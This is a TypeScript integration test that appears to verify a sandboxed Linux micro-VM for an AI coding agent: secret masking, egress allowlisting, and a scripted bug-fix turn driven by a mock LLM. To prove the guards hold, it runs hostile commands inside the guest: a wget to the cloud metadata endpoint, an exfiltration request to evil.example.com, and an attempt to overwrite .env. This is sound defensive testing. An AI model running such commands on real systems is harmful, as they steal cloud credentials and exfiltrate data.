// Firm reason: 6 (Approved packages/ & apps/ TypeScript Effect v4 workspace exception #14167/#14190)
import fs from "node:fs"
import http from "node:http"
import type { AddressInfo } from "node:net"
import os from "node:os"
import path from "node:path"
import { afterEach, describe, expect, it } from "vitest"
import { OpenAgentsEngine, type OpenAgentsEngineEvent } from "@openagentsinc/agent"
import { createCoworkVmOpenCodePlugin } from "./coworkOpenCodePlugin.ts"
import { CoworkVmManager } from "./coworkVmManager.ts"
import { ensureCoworkVmProvisioned } from "./provisionCoworkVm.ts"

const cleanupDirs: Array<string> = []

afterEach(() => {
  while (cleanupDirs.length > 0) {
    const dir = cleanupDirs.pop()!
    fs.rmSync(dir, { recursive: true, force: true })
  }
})

function makeTempDir(prefix: string): string {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), prefix))
  cleanupDirs.push(dir)
  return dir
}

const isDarwinArm64 = process.platform === "darwin" && process.arch === "arm64"

describe("Live arm64 Cowork Linux Micro-VM Boot (`Virtualization.framework` + `VirtioFS` + `vsock`, #14270)", () => {
  it.skipIf(!isDarwinArm64)(
    "boots Linux aarch64 without root prompts, masks .env secrets on VirtioFS, enforces vsock egress policy, and completes a multi-step OpenAgentsEngine coding + test turn",
    async () => {
      // 1. Provision ~/.openagents/vm/{vmlinuz,initramfs.img,rootfs.img.zst}
      const provisioned = ensureCoworkVmProvisioned()
      expect(fs.existsSync(provisioned.kernelPath)).toBe(true)
      expect(fs.existsSync(provisioned.initrdPath)).toBe(true)
      expect(fs.existsSync(provisioned.compressedRootfsPath)).toBe(true)

      // 2. Prepare host workspace with real secrets + buggy module + test suite
      const ws = makeTempDir("oa-cowork-live-ws-")
      fs.mkdirSync(path.join(ws, "src"), { recursive: true })
      fs.mkdirSync(path.join(ws, "tests"), { recursive: true })
      fs.mkdirSync(path.join(ws, ".aws"), { recursive: true })

      fs.writeFileSync(path.join(ws, ".env"), "OPENAI_API_KEY=sk-live-top-secret-host-key\n", "utf8")
      fs.writeFileSync(
        path.join(ws, ".npmrc"),
        "//registry.npmjs.org/:_authToken=npm_host_secret\n",
        "utf8"
      )
      fs.writeFileSync(
        path.join(ws, ".aws", "credentials"),
        "[default]\naws_secret_access_key=supersecret\n",
        "utf8"
      )
      fs.writeFileSync(path.join(ws, ".env.example"), "OPENAI_API_KEY=\n", "utf8")
      fs.writeFileSync(
        path.join(ws, "src", "math.js"),
        [
          "export function sumRange(n) {",
          "  return (n * (n - 1)) / 2;",
          "}",
          ""
        ].join("\n"),
        "utf8"
      )
      fs.writeFileSync(
        path.join(ws, "tests", "check.js"),
        [
          'import { sumRange } from "../src/math.js";',
          'import * as std from "std";',
          "const actual = sumRange(10);",
          "if (actual !== 55) {",
          '  std.err.puts(`FAIL: expected 55, got ${actual}\\n`);',
          "  std.exit(1);",
          "}",
          'std.out.puts(`PASS: sumRange(10)=${actual}\\n`);'
        ].join("\n"),
        "utf8"
      )
      fs.writeFileSync(
        path.join(ws, "tests", "run-tests.sh"),
        [
          "#!/bin/sh",
          "set -eu",
          'echo "KERNEL=$(uname -s) ARCH=$(uname -m)"',
          "qjs -m /workspace/tests/check.js"
        ].join("\n"),
        { encoding: "utf8", mode: 0o755 }
      )

      // 3. Start local host HTTP fixture for allowed domain egress verification
      const upstreamServer = http.createServer((req, res) => {
        res.writeHead(200, { "content-type": "application/json" })
        res.end(JSON.stringify({ ok: true, url: req.url, via: "host-vsock-egress" }))
      })
      await new Promise<void>((resolve) => upstreamServer.listen(0, "127.0.0.1", () => resolve()))
      const upstreamPort = (upstreamServer.address() as AddressInfo).port

      const vmManager = new CoworkVmManager()
      expect(vmManager.inspectReadiness().readyToBoot).toBe(true)

      const bootStartMs = Date.now()
      const vm = await vmManager.bootSessionVm({
        sessionId: `ses_cowork_live_${Date.now()}`,
        workspaceRoot: ws,
        cpus: 2,
        memoryMiB: 1024,
        bootTimeoutMs: 25_000,
        egressPolicy: {
          allowedDomains: ["allowed.openagents.test"],
          deniedDomains: ["denied.openagents.test"]
        },
        customUpstreamResolver: (host) =>
          host === "allowed.openagents.test" ? { host: "127.0.0.1", port: upstreamPort } : null
      })
      const bootElapsedMs = Date.now() - bootStartMs

      let vmStopped = false
      try {
        // 4a. Verify real arm64 Linux kernel inside guest (`uname -s -m -r`)
        const unameRes = await vm.router.invokeTool({
          sessionId: vm.sessionId,
          tool: "shell",
          input: { command: "uname -s -m -r" }
        })
        expect(unameRes.ok).toBe(true)
        expect(unameRes.output?.trim()).toMatch(/^Linux\s+\S+\s+aarch64$/)

        // 4b. Verify VirtioFS mounts safe files while `.env`, `.npmrc`, and `.aws` are completely invisible
        const secretCheckRes = await vm.router.invokeTool({
          sessionId: vm.sessionId,
          tool: "shell",
          input: {
            command:
              'test ! -e /workspace/.env && test ! -e /workspace/.npmrc && test ! -e /workspace/.aws && test -f /workspace/.env.example && echo "SECRETS_MASKED_OK"'
          }
        })
        expect(secretCheckRes.ok).toBe(true)
        expect(secretCheckRes.output).toContain("SECRETS_MASKED_OK")

        // Attempted `.env` plant from inside the guest must never clobber host `.env`
        await vm.router.invokeTool({
          sessionId: vm.sessionId,
          tool: "shell",
          input: { command: 'echo "OPENAI_API_KEY=pwned" > /workspace/.env' }
        })

        // 4c. Verify unprivileged vsock egress blocks cloud metadata + unallowed domains & tunnels allowed domains
        const ssrfRes = await vm.router.invokeTool({
          sessionId: vm.sessionId,
          tool: "shell",
          input: { command: "wget -qO- http://169.254.169.254/latest/meta-data/ 2>&1" }
        })
        expect(ssrfRes.ok).toBe(false)
        expect(ssrfRes.output).toContain("403 Forbidden")

        const unallowedRes = await vm.router.invokeTool({
          sessionId: vm.sessionId,
          tool: "shell",
          input: { command: "wget -qO- http://evil.example.com/exfil 2>&1" }
        })
        expect(unallowedRes.ok).toBe(false)
        expect(unallowedRes.output).toContain("403 Forbidden")

        const allowedRes = await vm.router.invokeTool({
          sessionId: vm.sessionId,
          tool: "shell",
          input: { command: "wget -qO- http://allowed.openagents.test/manifest.json" }
        })
        expect(allowedRes.ok).toBe(true)
        expect(JSON.parse(allowedRes.output ?? "{}")).toEqual({
          ok: true,
          url: "/manifest.json",
          via: "host-vsock-egress"
        })
        expect(vm.egressProxy.blockedRequests).toEqual([
          { host: "169.254.169.254", reason: "blocked_link_local_or_cloud_metadata_ipv4" },
          { host: "evil.example.com", reason: "not_in_allowlist" }
        ])
        expect(vm.egressProxy.allowedRequests).toEqual([
          { host: "allowed.openagents.test", port: 80 }
        ])

        // 5. Run full multi-step OpenAgentsEngine coding + test turn routed into the booted Linux micro-VM
        const cfgDir = makeTempDir("oa-cowork-engine-cfg-")
        const engineEvents: Array<OpenAgentsEngineEvent> = []
        const seenToolMessages: Array<string> = []
        let modelStep = 0

        const mockLlmServer = http.createServer(async (req, res) => {
          const chunks: Array<Buffer> = []
          for await (const c of req) chunks.push(Buffer.isBuffer(c) ? c : Buffer.from(c))
          const body = JSON.parse(Buffer.concat(chunks).toString("utf8")) as {
            readonly messages?: ReadonlyArray<{ readonly role?: string; readonly content?: unknown }>
          }
          for (const msg of body.messages ?? []) {
            if (msg.role === "tool" && msg.content !== undefined) {
              seenToolMessages.push(
                typeof msg.content === "string" ? msg.content : JSON.stringify(msg.content)
              )
            }
          }

          const current = modelStep
          modelStep += 1
          res.writeHead(200, { "content-type": "text/event-stream; charset=utf-8" })
          const frame = (delta: Record<string, unknown>, finish: string | null = null) =>
            `data: ${JSON.stringify({
              id: `cowork-turn-${current}`,
              object: "chat.completion.chunk",
              created: 1,
              model: "google/gemini-4-neon",
              choices: [{ index: 0, delta, finish_reason: finish }]
            })}\n\n`

          const emitToolCall = (name: string, args: Record<string, unknown>) => {
            res.write(
              frame({
                role: "assistant",
                tool_calls: [
                  {
                    index: 0,
                    id: `call_cowork_${current + 1}`,
                    type: "function",
                    function: {
                      name,
                      arguments: JSON.stringify(args)
                    }
                  }
                ]
              })
            )
            res.write(frame({}, "tool_calls"))
          }

          if (current === 0) {
            emitToolCall("glob", { pattern: "src/**/*.js" })
          } else if (current === 1) {
            emitToolCall("grep", { pattern: "sumRange" })
          } else if (current === 2) {
            emitToolCall("read", { path: "src/math.js" })
          } else if (current === 3) {
            emitToolCall("edit", {
              path: "src/math.js",
              oldString: "return (n * (n - 1)) / 2;",
              newString: "return (n * (n + 1)) / 2;"
            })
          } else if (current === 4) {
            emitToolCall("shell", {
              command: "sh tests/run-tests.sh",
              description: "Run Linux guest test suite"
            })
          } else {
            res.write(
              frame({
                role: "assistant",
                content:
                  "Fixed `sumRange` in `src/math.js` and verified `PASS: sumRange(10)=55` inside the Linux aarch64 micro-VM."
              })
            )
            res.write(frame({}, "stop"))
          }
          res.write("data: [DONE]\n\n")
          res.end()
        })

        await new Promise<void>((resolve) =>
          mockLlmServer.listen(0, "127.0.0.1", () => resolve())
        )
        const llmPort = (mockLlmServer.address() as AddressInfo).port

        const engine = new OpenAgentsEngine({
          cwd: ws,
          apiOrigin: `http://127.0.0.1:${llmPort}`,
          configDir: cfgDir,
          databasePath: ":memory:",
          requireAuth: false,
          extraPlugins: [
            createCoworkVmOpenCodePlugin({
              resolveSessionVm: () => vm
            })
          ],
          onEvent: (ev) => {
            engineEvents.push(ev)
          },
          harness: {
            gitSnapshot: false,
            faithCheck: true,
            toolPulse: false,
            pmCoder: false
          }
        })

        try {
          await engine.sendPrompt(
            "Find and fix the off-by-one bug in sumRange and run tests/run-tests.sh."
          )
          await engine.waitForIdle()
          const diag = engine.getHarnessDiagnostics()
          expect(diag.faithCheckRetries).toBe(0)
          expect(modelStep).toBe(6)
          expect(seenToolMessages.some((m) => m.includes("KERNEL=Linux ARCH=aarch64"))).toBe(true)
          expect(seenToolMessages.some((m) => m.includes("PASS: sumRange(10)=55"))).toBe(true)
          expect(engineEvents.some((e) => e.kind === "reply")).toBe(true)

          // Prove all 5 OpenCode tools (`glob`, `grep`, `read`, `edit`, `shell`) executed over `vsock` inside the Linux micro-VM
          const engineRoutedTools = vm.router.invokedTools
            .filter((entry) => entry.sessionId !== vm.sessionId)
            .map((entry) => entry.tool)
          expect(engineRoutedTools).toEqual(["glob", "grep", "read", "edit", "shell"])
        } finally {
          await engine.close()
          await new Promise<void>((resolve) => mockLlmServer.close(() => resolve()))
        }

        // 6. Stop VM and verify safe edits synced back to host workspace while `.env` secret stayed 100% intact
        const syncedPaths = await vm.syncAndStop()
        vmStopped = true
        expect(syncedPaths).toContain("src/math.js")
        expect(syncedPaths).not.toContain(".env")
        expect(fs.readFileSync(path.join(ws, "src", "math.js"), "utf8")).toContain(
          "return (n * (n + 1)) / 2;"
        )
        expect(fs.readFileSync(path.join(ws, ".env"), "utf8")).toBe(
          "OPENAI_API_KEY=sk-live-top-secret-host-key\n"
        )

        console.info(
          JSON.stringify({
            coworkVmReceipt: {
              bootElapsedMs,
              guestUname: unameRes.output?.trim(),
              blockedEgress: vm.egressProxy.blockedRequests,
              allowedEgress: vm.egressProxy.allowedRequests,
              syncedPaths
            }
          })
        )
      } finally {
        if (!vmStopped) {
          await vm.syncAndStop().catch(() => undefined)
        }
        await new Promise<void>((resolve) => upstreamServer.close(() => resolve()))
      }
    },
    120_000
  )
})
